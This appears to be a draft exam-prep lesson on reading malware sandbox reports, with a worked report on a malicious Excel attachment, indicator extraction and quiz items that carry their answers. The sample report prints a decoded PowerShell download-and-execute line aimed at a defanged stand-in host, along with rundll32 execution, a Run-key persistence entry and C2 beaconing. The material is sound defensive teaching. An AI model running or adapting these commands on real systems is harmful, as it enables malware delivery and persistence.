---
id: cbr-l-3.6
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-3.6]
lang: en
title: "Reading a sandbox or detonation chamber report"
summary: "How a malware sandbox (detonation chamber) analyzes a file, and how to read its output report: file hashes and type, verdict and score, processes, file and registry changes, network connections, URLs and domains, signatures and MITRE ATT&CK mappings."
origin: ai-draft
sources:
  - url: https://csrc.nist.gov/glossary/term/sandbox
    title: "Sandbox (NIST CSRC glossary)"
    checked: 2026-11-25
    expect: ["sandbox"]
  - url: https://csrc.nist.gov/pubs/sp/800/83/r1/final
    title: "NIST SP 800-83 Rev. 1, Guide to Malware Incident Prevention and Handling for Desktops and Laptops"
    checked: 2026-11-25
    expect: ["malware"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
The email gateway quarantined an attachment named `Remittance_Advice_Nov.xlsm` sent to the accounts payable team, and automatically submitted it to the company's malware sandbox. The report comes back with a verdict of "malicious, score 92/100" and four pages of detail. The SOC lead asks the analyst to read the report and produce three things: a short explanation of what the file does, the list of indicators to block and hunt for, and an answer to whether any user opened it before the gateway caught it.
:::

## What you need to know

### What a sandbox does

A **sandbox**, or **detonation chamber**, is an isolated, instrumented environment, usually a virtual machine, where a suspicious file or URL is opened and its behavior recorded. It is **dynamic analysis**: the file runs, and the sandbox watches what happens without risk to production systems. Most sandboxes also perform **static analysis** of the file (type, hashes, embedded objects, strings) before running it.

Sandboxes can be evaded. Malware may check for virtual machines, wait before acting, or need user interaction. A clean report does not prove a file is safe.

### Sections of a typical report

| Section | Contents | Why it matters |
|---|---|---|
| Summary / verdict | Malicious, suspicious or clean, a threat score, a family name if known | Quick triage |
| File details | Name, size, file type, MD5, SHA-1, SHA-256, sometimes fuzzy hashes | Identify and search for the file |
| Static analysis | Macros, embedded objects, strings, imports, packer, signatures, certificates | What the file contains before running |
| Process activity | Process tree with command lines | What ran and in what order |
| File system activity | Files created, modified, deleted | Dropped payloads, persistence |
| Registry activity | Keys created or changed | Persistence, configuration |
| Network activity | DNS queries, HTTP requests, IPs, ports, URLs, user agents | C2 and download infrastructure |
| Behavioral signatures | Rules matched, such as "Office spawns PowerShell" | Why the verdict is malicious |
| MITRE ATT&CK mapping | Techniques observed | Common language for TTPs |
| Artifacts | Dropped files, memory dumps, PCAP, screenshots | Further analysis |

### Reading the output

1. **Start with the verdict and score**, but do not stop there. Check why the sandbox decided.
2. **Read the process tree** from the top. Look for unusual parent and child pairs (Excel starting PowerShell or cmd).
3. **Decode command lines**: encoded PowerShell, rundll32 calls, script interpreters.
4. **List network indicators**: domains, IPs, URLs, and what was downloaded.
5. **List file and registry indicators**: dropped files with hashes and paths, persistence keys, scheduled tasks.
6. **Map to ATT&CK** to describe the behavior and to guide hunting.
7. **Check for evasion**: if little happened, consider whether the sample detected the sandbox.

### Turning a report into action

- **Block**: hashes in EDR, domains and IPs at proxy and firewall, the URL at the web filter.
- **Hunt**: search EDR and proxy logs for the hashes, domains and process patterns across the estate.
- **Scope**: check which users received the email and who opened it.
- **Share**: add indicators to the TIP.

### Static versus dynamic results

The static part of the report often answers different questions from the dynamic part. Static analysis can show embedded URLs, suspicious API imports (for example functions used to allocate memory in another process), a packer, or a digital signature from a stolen certificate, even if the sample does nothing in the sandbox. Dynamic analysis shows what the sample actually did in that environment on that day. When the two disagree, such as many suspicious imports but no activity at runtime, suspect sandbox evasion and try a longer run, a different operating system image, or simulated user activity.

### Report quality checks

Before you rely on a report, check that the sample ran under conditions it needs: the right application (Excel for an .xlsm, a PDF reader for a PDF), macros enabled if the test requires it, internet access if it downloads a second stage, and enough run time. A report that shows "no network activity" from a sandbox without internet access proves little about the sample's real behavior.

## How it works in practice

The analyst summarizes the sandbox report.

```text
Sandbox report: Remittance_Advice_Nov.xlsm
Verdict: MALICIOUS   Score: 92/100   Family: loader (generic)

File
  Type: Microsoft Excel 2007+ macro-enabled   Size: 48,212 bytes
  SHA-256: 6e0b4c...a913   MD5: 2f9d...77c1
Static
  VBA macro with AutoOpen; obfuscated strings; references "WScript.Shell"

Process tree
  EXCEL.EXE
   └─ cmd.exe /c powershell -nop -w hidden -enc JABjAD0A...
       └─ powershell.exe
           └─ rundll32.exe C:\Users\Public\Libraries\upd.dll,Start
Decoded PowerShell
  $c=New-Object Net.WebClient; $c.DownloadFile('hxxps://docs-cdn.invoice-share[.]example/u.png',
  'C:\Users\Public\Libraries\upd.dll')

Files
  Created C:\Users\Public\Libraries\upd.dll   SHA-256: b14e...0c22 (PE DLL, renamed as .png on server)
Registry
  HKCU\Software\Microsoft\Windows\CurrentVersion\Run  "LibUpdate" = rundll32.exe ...upd.dll,Start
Network
  DNS docs-cdn.invoice-share[.]example -> 203.0.113.141
  HTTPS GET /u.png (212 KB)
  HTTPS POST 198.51.100.66:443 /api/v2/check every 60 s (after DLL start)
Signatures matched
  Office application spawns shell; Encoded PowerShell; Download of PE file disguised as image;
  Run key persistence; Periodic beaconing
ATT&CK
  T1566.001 Spearphishing Attachment, T1204.002 User Execution: Malicious File,
  T1059.001 PowerShell, T1218.011 Rundll32, T1547.001 Registry Run Keys, T1071.001 Web Protocols
```

### The analyst's output

What it does: when opened with macros enabled, the spreadsheet runs encoded PowerShell, which downloads a DLL disguised as an image, runs it with rundll32, sets a Run key for persistence, and beacons to a C2 server every minute.

Indicators to block and hunt: both SHA-256 hashes, the domain and its IP, the C2 IP 198.51.100.66, the path `C:\Users\Public\Libraries\upd.dll`, the Run value `LibUpdate`, and the process pattern Excel -> cmd -> PowerShell.

Did anyone open it? The gateway quarantined three copies but released one to a user two minutes earlier, before the verdict. EDR search for the DLL hash finds it on AP-PC-07. That host is isolated, and the case moves to incident response.

### Review a difference between two environments
A report describes a file that produced a warning in the analysis environment. A workstation inventory lists a file with the same name, but the recorded digests differ. The software team confirms that two versions of an approved installer used that filename during the week. The report alone cannot identify which version the workstation received.

Ask the endpoint owner for the retained file identity, download time and available execution history. Compare the digest against the exact object named in the analysis report. If the endpoint record shows only a download, keep execution as an open question. Record the copy and version that the verdict covers so a later reviewer does not apply the conclusion to every installer with that name.

:::predict The sandbox shows Excel spawning encoded PowerShell, which downloads a DLL, creates a Run key, and begins a 60-second beacon. EDR finds the DLL hash on AP-PC-07, while the gateway released one copy shortly before the verdict. What should the analyst conclude and do?
Treat the file as malicious and AP-PC-07 as affected, preserve the report and indicators, and continue incident response on that host because endpoint evidence confirms execution beyond the sandbox verdict.
:::

```oca-lab
{
  "id": "cbrops-l-3.6-case-branch",
  "type": "branch",
  "title": "Respond to a confirmed malicious file",
  "prompt": "Use the case evidence at each step. Choose the supported defensive administration action.",
  "start": "assess",
  "nodes": {
    "assess": {
      "prompt": "A gateway blocked most copies of a malicious attachment. Endpoint telemetry matches the sandbox file on AP-PC-07. What needs attention?",
      "choices": [
        {
          "label": "Close the case because the gateway quarantined most copies and the sandbox verdict is only a score.",
          "verdict": "avoid",
          "outcome": "A device with a matching file remains unexamined.",
          "explain": "Quarantine totals describe gateway actions. They cannot establish the state of AP-PC-07."
        },
        {
          "label": "Treat AP-PC-07 as affected, preserve the sandbox and EDR evidence, and follow the incident process for isolation and scope review.",
          "next": "confirm",
          "verdict": "best",
          "outcome": "The affected device enters the incident workflow.",
          "explain": "The endpoint match is evidence that gateway filtering did not contain every copy."
        }
      ]
    },
    "confirm": {
      "prompt": "Another laptop received the message but has no endpoint report for that hour. How should the incident lead classify it?",
      "choices": [
        {
          "label": "Mark the laptop clean because the endpoint console has no matching event.",
          "verdict": "avoid",
          "outcome": "The scope report treats a collection gap as a clean scan.",
          "explain": "The unavailable hour is precisely when endpoint evidence is needed."
        },
        {
          "label": "Track it as exposed pending endpoint review and request the missing telemetry.",
          "verdict": "best",
          "outcome": "The team can follow up on the visibility gap.",
          "explain": "Delivery establishes exposure. Neither execution nor a clean result follows from a missing report."
        }
      ]
    }
  }
}
```

:::warning Common pitfalls
- **Trusting the score alone.** Read the behaviors that produced it.
- **Treating a clean report as proof of safety.** Malware can detect sandboxes or wait.
- **Ignoring dropped files.** Second-stage payloads have their own hashes to block and hunt.
- **Missing persistence.** Registry, scheduled tasks and services in the report tell you what to clean.
- **Blocking without hunting.** Check whether the file already ran somewhere before the block.
:::

:::exam-lens Exam focus
- Describe what a sandbox or detonation chamber does.
- Interpret a sandbox report: hashes, process tree, file, registry and network activity, signatures and ATT&CK mappings.
- Extract indicators and decide on actions from the report.
:::

## Summary

- A sandbox runs suspicious files in isolation and records their behavior.
- Reports include verdict, hashes, process tree, file, registry and network activity.
- Process trees and decoded command lines show how the attack works.
- Network and file indicators feed blocking and hunting.
- Sandboxes can be evaded, so combine their results with other evidence.
